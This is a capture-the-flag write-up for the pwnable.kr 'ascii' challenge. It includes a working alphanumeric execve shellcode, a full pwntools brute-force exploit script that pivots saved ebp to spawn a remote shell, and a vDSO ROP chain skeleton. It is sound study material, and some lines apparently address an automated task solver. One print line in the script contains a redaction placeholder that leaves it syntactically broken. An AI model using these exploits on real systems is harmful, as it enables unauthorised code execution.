# pwnable.kr — `ascii` (Grotesque / pwn, 150 pts)

> **Bypass the alphanumeric ascii armor and execute your shellcode!**
> Connect: `nc target 1337` (the binary is served via `socat`). The original
> challenge is reached with `ssh ascii@pwnable.kr -p2222 (pw: guest)`.

The binary is a **statically-linked i386 ELF** (`EXEC`, no PIE, base `0x08048000`).
The difficulty is not finding the bug — there is a trivial stack buffer overflow —
but that **every byte of input is restricted to printable ASCII (`0x20`–`0x7f`)**,
which makes the usual “jump to shellcode / ROP” primitives impossible because both
the shellcode address (`0x80000000`) and the binary's gadgets (`0x0804xxxx`) contain
non-ASCII bytes.

This writeup explains the bug, the constraint, and **two complete solution paths**:

* **Path A (recommended for the `nc target 1337` / docker target):** partial
  overwrite of saved `ebp` to pivot `main`'s `leave; ret` onto a stack slot that
  still holds `0x80000000`, then run a 100 % alphanumeric `execve("/bin/sh")`
  shellcode. Works with default ASLR; needs a brute-force loop (~hundreds to a
  few thousand attempts), all inside a single script.
* **Path B (the intended `ssh` solution):** a ROP chain built from gadgets inside
  the ASLR'd **vDSO**. Reliable only when the stack rlimit is `unlimited`
  (`ulimit -s unlimited`), which reduces vDSO randomisation to 8 bits (~256 tries).

Either path drops a shell; the flag is then read with `cat /app/flag`
(in the docker target `flag` is mode `0444`, so **no `setregid` is required**).

---

## 1. Binary analysis

`checksec`:

```
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled          <- stack/heap are NOT executable
PIE:        No PIE (0x8048000)   <- binary base is fixed
Stripped:   No
```

There is no libc to ROP into (static binary). The only memory regions that can ever
hold executable code are: the fixed binary (`0x08048000`), the ASLR'd vDSO, and the
`mmap`'d RWX region the program itself creates.

### `main` (decompiled)

```c
int main(void) {
    uint8_t *buf = mmap((void*)0x80000000, 0x1000,
                        PROT_READ|PROT_WRITE|PROT_EXEC,   // prot = 7  -> RWX!
                        MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED, -1, 0);
    if (buf != (uint8_t*)0x80000000) { puts("mmap failed. tell admin"); exit(1); }

    printf("Input text : ");
    unsigned int i = 0;
    do {
        if (i > 399) break;            // at most 400 bytes (0x190)
        buf[i] = getchar();            // NOTE: the byte is stored FIRST
        i++;
    } while (is_ascii((char)buf[i-1]));// and checked AFTER -> the breaking
                                       // byte is also written into buf[]
    puts("triggering bug...");
    return vuln();                    // tail-call
}
```

### `is_ascii`

```c
int is_ascii(int c) { return c > 0x1f && c <= 0x7f; }   // 0x20..0x7f, printable ASCII
```

So **only bytes in `0x20`–`0x7f` are accepted**; the first non-printable byte
(e.g. `\n` = `0x0a`, `\x00`, EOF=`0xff`, …) stops the loop **but is still stored**
in the RWX buffer at `0x80000000+i`.

### `vuln`

```c
char *vuln(void) {
    char dst[168];                    // 0xa8 bytes  (lea -0xa8(%ebp))
    return strcpy(dst, (const char*)0x80000000);   // 2-arg copy until NUL
}
```

`vuln` does `sub $0xb8,%esp; movl $0x80000000,0x4(%esp); lea -0xa8(%ebp),%eax;
mov %eax,(%esp); call strcpy(PLT); leave; ret`. The PLT call resolves (via an
`IRELATIVE` relocation) to `strcpy`. It copies from the fixed RWX buffer
`0x80000000` into a **168-byte** stack buffer — a classic stack overflow.

---

## 2. The vulnerability and the ASCII constraint

* The RWX buffer can hold up to **400 bytes**, the destination is only **168 bytes**
  → we control `saved ebp` (at `ebp+0`) and the **return address** (at `ebp+4`)
  and everything above.
* `strcpy` copies until it hits a `0x00` byte. Because our input is all printable
  ASCII there is no embedded NUL; the copy continues until the byte that stopped
  the `getchar` loop. Sending a single **`0x00`** as the terminator is ideal:
  it both stops the loop *and* is the NUL at which `strcpy` halts, and it lands
  exactly one byte past the last byte we wrote — see Path A.
* **The catch:** every byte we place on the stack (including any fake return
  address / ROP word) must itself be printable ASCII (`0x20`–`0x7f`).

So we may **not** write `0x80000000` as a return address (`0x80` is non-ASCII),
and we may **not** use gadgets from the fixed binary (`0x08`, `0x04` are
non-ASCII). The shellcode itself, sitting at `0x80000000`, must therefore be
**alphanumeric**, and we need a way to redirect execution to `0x80000000`
using only ASCII bytes.

### Key observation — a surviving `0x80000000` on the stack

`main` stores the `mmap` return value (`0x80000000`) in a local at
`[esp+0x28]`. Working through the prologue (`push ebp; mov ebp,esp; push ebx;
and esp,~0xf; sub esp,0x30`) and the `call vuln` frame, that local ends up at a
fixed offset from `vuln`'s frame base:

```
0x80000000  lives at   [vuln_ebp + 0x30]   == [main_ebp - 0x14]
```

(This matches the empirical GDB dump from the public writeups: the value
`0x80000000` sits in `main`'s frame, above `vuln`'s saved `ebp`/return slot, and
is **not** overwritten by the upward-growing `strcpy` as long as the payload
stops in time.) Both solution paths rely on this surviving pointer.

---

## 3. Path A — `ebp`-pivot (works against `nc target 1337`, no `ulimit`)

### 3.1 The pivot

`vuln`'s epilogue is `leave; ret`. With the **return address left untouched** (we
only overflow one byte into `saved ebp`), `vuln` returns to `main` normally.
`main`'s epilogue is:

```
8048fcb:  mov  -0x4(%ebp), %ebx      ; uses ebp = our overwritten value P
8048fce:  leave                       ; esp = P; pop ebp  -> esp = P+4
8048fcf:  ret                         ; eip = [P+4]
```

So if we set the saved `ebp` to a value `P` such that **`[P+4] == 0x80000000`**,
`main`'s `ret` will jump straight into our alphanumeric shellcode. From §2 the
`0x80000000` pointer sits at `[main_ebp - 0x14]`; therefore we need

```
P + 4 == (main_ebp) - 0x14    =>    P == main_ebp - 0x18
```

i.e. we want to turn the saved `ebp` value `E = main_ebp` into `E - 0x18`.

### 3.2 Partial overwrite with a NUL terminator

We do **not** know `E` (ASLR), so we can only safely touch its low byte and keep
the high bytes intact. Send exactly **168 (shellcode) + 1 byte `B` + 1 byte
`0x00`**:

* `strcpy` writes bytes `0..168` and then the terminating `0x00` at index 169.
* On the stack that means: `saved ebp` byte 0 = `B`, byte 1 = `0x00` (from the
  terminator), bytes 2/3 = original → `P = (E & 0xffff0000) | (0x00 << 8) | B`.
* The return address (`vuln_ebp+4`) is **untouched** → `vuln` returns to `main`.

For `P == E - 0x18` we need (no-borrow case) `E_byte1 == 0x00` and
`B == E_byte0 - 0x18`. `E = main_ebp`; `main_ebp` is 16-aligned so
`E_byte0 ∈ {0x0c,0x1c,…,0xfc}` (low nibble `c`). The ASCII-reachable subset is:

```
E_byte0: 0x3c 0x4c 0x5c 0x6c 0x7c 0x8c   ->   B: 0x24 0x34 0x44 0x54 0x64 0x74
```

i.e. ~6/16 of `E_byte0` values are hittable, and we still need `E_byte1 == 0x00`
(the part of stack ASLR that lands in byte 1). This is a **statistical** attack —
exactly the published result (the original writeups report success after a few
hundred to a few thousand tries). A single brute-force script handles it.

> Tip: also try the **borrow case** (`E_byte0 < 0x18`, needs `E_byte1 == 0x01`,
> `B == E_byte0 + 0xe8`); it is rarer but adds coverage. The script below cycles
> `B` over the six no-borrow candidates.

### 3.3 Payload layout (Path A)

```
[ 168 bytes : alphanumeric shellcode, 'G'-padded ] [ 1 byte B ] [ 1 byte 0x00 ]
   bytes 0..167  -> vuln's 168-byte buffer (overflow filler)
   byte  168     -> saved ebp byte 0  (= B)
   byte  169     -> saved ebp byte 1  (= 0x00, the strcpy terminator / loop breaker)
   bytes 170..   -> return address etc. are LEFT UNTOUCHED
```

The shellcode itself is **executed from `0x80000000`** (the RWX buffer), not from
the stack. The stack copy only exists to place `B`/`0x00` on the saved `ebp`.

### 3.4 Alphanumeric shellcode (100 % ASCII, tested)

At shellcode entry (after `main`'s `ret`) we have `esp = E - 0x10` and the
surviving `0x80000000` pointer still sits at `[esp - 4] == [E - 0x14]`. The
shellcode below:

1. recovers `0x80000000` from `[esp-4]` via four `dec esp` + `pop eax`
   (`dec esp` = `0x4c 'L'` is ASCII; this realigns `esp` onto the pointer slot),
2. stashes it in `edi`,
3. builds an XOR key `0xd7d7c78a` in `esi`  (chosen so that
   `0x47474747 ^ 0xd7d7c78a == 0x909080cd` = `int 0x80; nop; nop`),
4. self-modifies the RWX buffer: `xor [0x80000060], esi` patches the `'GGGG'`
   placeholder at offset `0x60` into `cd 80 90 90`,
5. pushes `"/bin//sh\0"` on the stack (all-ASCII immediates), sets
   `ebx=&string, ecx=0, edx=0, eax=11`,
6. falls through the `'G'` (`inc edi`) nops into the patched `int 0x80`
   → `execve("/bin//sh", NULL, NULL)`.

```python
from pwnlib.asm import asm
sc  = b""
sc += asm("dec esp; dec esp; dec esp; dec esp; pop eax", arch='i386')   # eax = 0x80000000
sc += asm("push eax; pop edi", arch='i386')                             # edi = 0x80000000 (saved)
sc += asm("push 0x20; pop eax; xor al, 0x20", arch='i386')             # eax = 0
sc += asm("dec eax", arch='i386')                                        # eax = 0xffffffff
sc += asm("xor eax, 0x28283875", arch='i386')                           # eax = 0xd7d7c78a (key)
sc += asm("push eax; pop esi", arch='i386')                             # esi = key
sc += asm("push edi; pop eax", arch='i386')                             # eax = 0x80000000
sc += asm("xor al, 0x60", arch='i386')                                  # eax = 0x80000060
sc += asm("xor [eax], esi", arch='i386')                                 # patch [0x60] -> cd 80 90 90
sc += asm("push 0x20; pop eax; xor al, 0x20", arch='i386')              # eax = 0
sc += asm("push eax", arch='i386')                                        # push NUL (string terminator)
sc += asm("push 0x68732f2f", arch='i386')                               # "//sh"
sc += asm("push 0x6e69622f", arch='i386')                               # "/bin"
sc += asm("push esp; pop ebx", arch='i386')                              # ebx -> "/bin//sh\0"
sc += asm("push eax; pop ecx", arch='i386')                             # ecx = 0
sc += asm("push eax; pop edx", arch='i386')                             # edx = 0
sc += asm("push 0x20; pop eax; xor al, 0x2b", arch='i386')             # eax = 0x0b (execve)
sc += b"G" * (0x60 - len(sc))                                            # 'G' = inc edi nops
sc += b"GGGG"                                                            # placeholder @0x60 -> patched
assert len(sc) == 100 and all(0x20 <= b <= 0x7f for b in sc)
```

Hex (100 bytes, all `0x20`–`0x7f`):

```
4c4c4c4c 58505f 6a20583420 483575382828 505e 575834603130
6a20583420 50 682f2f7368 682f62696e 545b 5059 505a 6a2058342b
47*43 47474747
```

```
4c4c4c4c58505f6a20583420483575382828505e5758346031306a2058342050682f2f7368682f62696e545b5059505a6a2058342b4747474747474747474747474747474747474747474747474747474747474747474747474747474747474747474747
```

This was verified locally: a harness that mmaps `0x80000000` RWX, places the
shellcode, sets up `[esp-4]=0x80000000`, and `jmp`s in spawns `/bin/sh` and runs
commands (`echo`, `id`, `cat …`) correctly.

### 3.5 Path-A exploit (brute force, single script)

```python
#!/usr/bin/env python3
# pwnable.kr ascii -- ebp-pivot + alphanumeric execve shellcode
# Works against `nc target 1337` with default ASLR. Brute forces the
# saved-ebp partial overwrite (~hundreds-to-thousands of attempts).
from pwn import *
context.arch, context.os = 'i386', 'linux'
context.log_level = 'warning'

HOST, PORT = 'target', 1337

# ---- 100-byte alphanumeric execve("/bin//sh", NULL, NULL) shellcode ----
sc = bytes.fromhex(
    "4c4c4c4c58505f6a20583420483575382828505e575834603130"
    "6a2058342050682f2f7368682f62696e545b5059505a6a2058342b"
    + "47"*(0x60-0x35) + "47474747"
)
assert len(sc) <= 168 and all(0x20 <= b <= 0x7f for b in sc)

SHELLCODE = sc + b"G"*(168 - len(sc))      # pad the buffer region to 168 bytes

# Candidate low bytes B that turn saved ebp into (main_ebp - 0x18) for the
# hittable E_byte0 values (no-borrow case). Cycle through them.
B_CANDS = [0x24, 0x34, 0x44, 0x54, 0x64, 0x74]

def attempt(B):
    payload = SHELLCODE + bytes([B]) + b"\x00"     # 168 + 1 + 1(NUL terminator)
    try:
        io = remote(HOST, PORT, timeout=4)
        io.sendafter(b'Input text : ', payload)
        # give the server a moment to exec the shell, then issue a command
        sleep(0.15)
        io.sendline(b'echo PWNED_$(cat /app/flag)')
        data = io.recvrepeat(0.8)
        io.close()
        if b'PWNED_' in data:
            # strip the echo prefix to recover the flag
            idx = data.find(b'PWNED_') + len(b'PWNED_')
            flag = data[idx:].split(b'\n')[0].strip()
            return flag, data
    except Exception:
        pass
    return None, b''

def main():
    attempts = 0
    while True:
        for B in B_CANDS:
            attempts += 1
            flag, data = attempt(B)
            if attempts % 25 == 0:
                print(f"[*] {attempts} attempts so far...")
            if flag:
                print(f"[+] SUCCESS after {attempts} attempts (B=0x{***REDACTED***})")
                print(f"[+] flag: {flag.decode(errors='replace')}")
                return
    # script keeps running until it hits the winning (ASLR layout, B) combo

if __name__ == '__main__':
    main()
```

Run it once (it loops internally — **one** bash command, not one turn per
attempt). Expect the flag within a few minutes. Then submit it to the flag
checker.

> If, after several thousand attempts, Path A never hits, the deterministic
> nibble of `E_byte1` is non-zero for this exact environment; switch to Path B
> below (or run the binary locally with `ulimit -s unlimited` to use the vDSO
> gadgets and a one-shot payload).

---

## 4. Path B — vDSO ROP (the intended `ssh` solution)

When you can run the binary yourself with `ulimit -s unlimited` (as on the real
`ssh ascii@pwnable.kr`), the legacy mmap layout is used and the vDSO keeps only
**8 bits of randomisation** (256 tries). The vDSO is the only executable region
whose address can land entirely in the ASCII range, so it supplies ASCII-usable
gadgets.

### 4.1 Strategy

After the overflow we *do* overwrite the return address (with an ASCII vDSO
gadget) and the words above it. The ROP chain must simply “pop” stack words until
the **surviving `0x80000000`** at `[vuln_ebp + 0x30]` is the next thing `ret`
pops. The distance from the return slot (`vuln_ebp+4`) to that pointer
(`vuln_ebp+0x30`) is `0x2c = 44` bytes = **11 dwords** (10 pops + the final
`ret` target).

Dump the vDSO at runtime and grep for ASCII gadgets (the gadget *address* must
have all four bytes in `0x20`–`0x7f`):

```
ascii@pwnable:~$ ulimit -s unlimited
ascii@pwnable:~$ gdb ./ascii
(gdb) b *main
(gdb) r
(gdb) i proc m               # note the vDSO base, e.g. 0x55570000
(gdb) dump memory /tmp/vdso <vdso_base> <vdso_base+0x1000>
$ ROPgadget --binary /tmp/vdso | grep 'pop'
0x...b59 : pop ebp ; pop edx ; pop ecx ; ret     # pops 3, then rets (4 dwords)
0x...b5a : pop edx ; pop ecx ; ret                # pops 2, then rets (3 dwords)
```

### 4.2 Chain (consumes 4 + 4 + 3 = 11 dwords, then `ret` → `0x80000000`)

```
[vuln_ebp+0x04]  gadget @ b59  (pop ebp; pop edx; pop ecx; ret)
[vuln_ebp+0x08]  'GGGG'  -> ebp
[vuln_ebp+0x0c]  'GGGG'  -> edx
[vuln_ebp+0x10]  'GGGG'  -> ecx
[vuln_ebp+0x14]  gadget @ b59  (ret target)
[vuln_ebp+0x18]  'GGGG'
[vuln_ebp+0x1c]  'GGGG'
[vuln_ebp+0x20]  'GGGG'
[vuln_ebp+0x24]  gadget @ b5a  (pop edx; pop ecx; ret)
[vuln_ebp+0x28]  'GGGG'  -> edx
[vuln_ebp+0x2c]  (leftover counter word, low byte patched by the \x9d terminator)
[vuln_ebp+0x30]  0x80000000   <-- surviving mmap pointer, ret target!
```

The chain is 168 (buffer) + 4 (saved ebp `'GGGG'`) + 44 (ROP) = **212 ASCII bytes**,
followed by a single non-ASCII terminator **`\x9d`** (it stops the `getchar` loop
and, via the loop, sets `ebx = 0x80000000 + 0xd4` — a pointer into the RWX buffer,
handy for the shellcode). `strcpy` then copies 213 bytes; the NUL it appends
lands at `vuln_ebp+0x2d`, leaving the `0x80000000` at `+0x30` intact (its low
byte is already `0x00`).

### 4.3 Register state at shellcode entry (Path B)

After the final `ret`, `eip = 0x80000000` and `ebx = 0x800000d4` (the getchar
loop's last `lea (%edx,%eax,1),%ebx`). So Path B can address the self-modify
patch *relative to* `ebx`: `push ebx; pop eax; sub al, 0x74` ⇒
`eax = 0x80000060`, then `xor [eax], esi` patches the placeholder. Build the key
the same way (`esi = 0xd7d7c78a`), push `/bin//sh\0`, set `ecx=edx=0`,
`eax=11`, fall into `int 0x80`. The published Path-B shellcode also calls
`setregid(1043, 1043)` first (the `ascii_pwn` group on pwnable.kr); on the
docker target the flag is `0444` so plain `execve` is enough.

### 4.4 Path-B skeleton (local, with vDSO base read from /proc)

```python
from pwn import *
context.arch='i386'; context.os='linux'
sc = bytes.fromhex("...")        # the 100-byte shellcode (or the ebx-relative variant)
VDSO = 0x55570000               # read from /proc/<pid>/maps locally, or brute force
g1 = p32(VDSO + 0xb59)          # pop ebp; pop edx; pop ecx; ret
g2 = p32(VDSO + 0xb5a)          # pop edx; pop ecx; ret
G  = b'GGGG'
payload  = sc + b'G'*(168-len(sc))      # 168-byte buffer
payload += G                            # saved ebp
payload += g1 + G*3                     # 4 dwords
payload += g1 + G*3                     # 4 dwords
payload += g2 + G                       # 3 dwords
payload += b'\x9d'                      # terminator -> ebx = 0x800000d4
io = process('./ascii') if input('remote? ')=='n' else remote('target',1337)
io.sendafter(b'Input text : ', payload); io.interactive()
```

Brute-force `VDSO` over `0x55560000..0x55570000` (256 candidates) when remote
without `/proc`.

---

## 5. Retrieving the flag

Once the shell spawns, the flag is readable directly (docker target sets
`flag` to `0444`):

```sh
cat /app/flag
```

The flag is of the form `flag{***REDACTED***}` and should be submitted to the flag
checker. *(Flag value redacted.)*

---

## 6. Debugging / practical notes

* The shellcode runs from `0x80000000` (RWX) and **self-modifies** — that is the
  only way to emit `int 0x80` (`0xcd 0x80`) under the ASCII filter, because
  `0x47 ^ 0x47 ^ …` (all-ASCII operands) can never set bit 7 of a byte. The XOR
  *key* lives in a register (`esi`), not in the input, so it may hold non-ASCII
  bits; only the buffer placeholder (`'GGGG'`) must be ASCII.
* `push imm32` (`0x68 …`) and `push imm8` (`0x6a …`) are both ASCII opcodes, and
  `/bin//sh` (`0x2f 0x62 0x69 0x6e 0x2f 0x2f 0x73 0x68`) is entirely printable,
  so the string is built with plain `push` instructions and a `push eax`(=0) for
  the NUL terminator.
* Send raw bytes (incl. `\x00` or `\x9d`) with `pwntools` `remote()`; do **not**
  use `echo`/`print` which mangle NULs.
* To debug locally, copy the binary to a writable path
  (`cp /testbed/ascii /tmp/mine/ascii`) so `gdb`/`pwntools` can attach and read
  `/proc/<pid>/maps` for the vDSO base.
* The `getchar` loop stores the terminating byte too; in Path A that byte is
  `\x00` (so it doubles as the `strcpy` terminator and zeroes `saved ebp` byte
  1); in Path B it is `\x9d` (leaving `ebx` pointing into the buffer).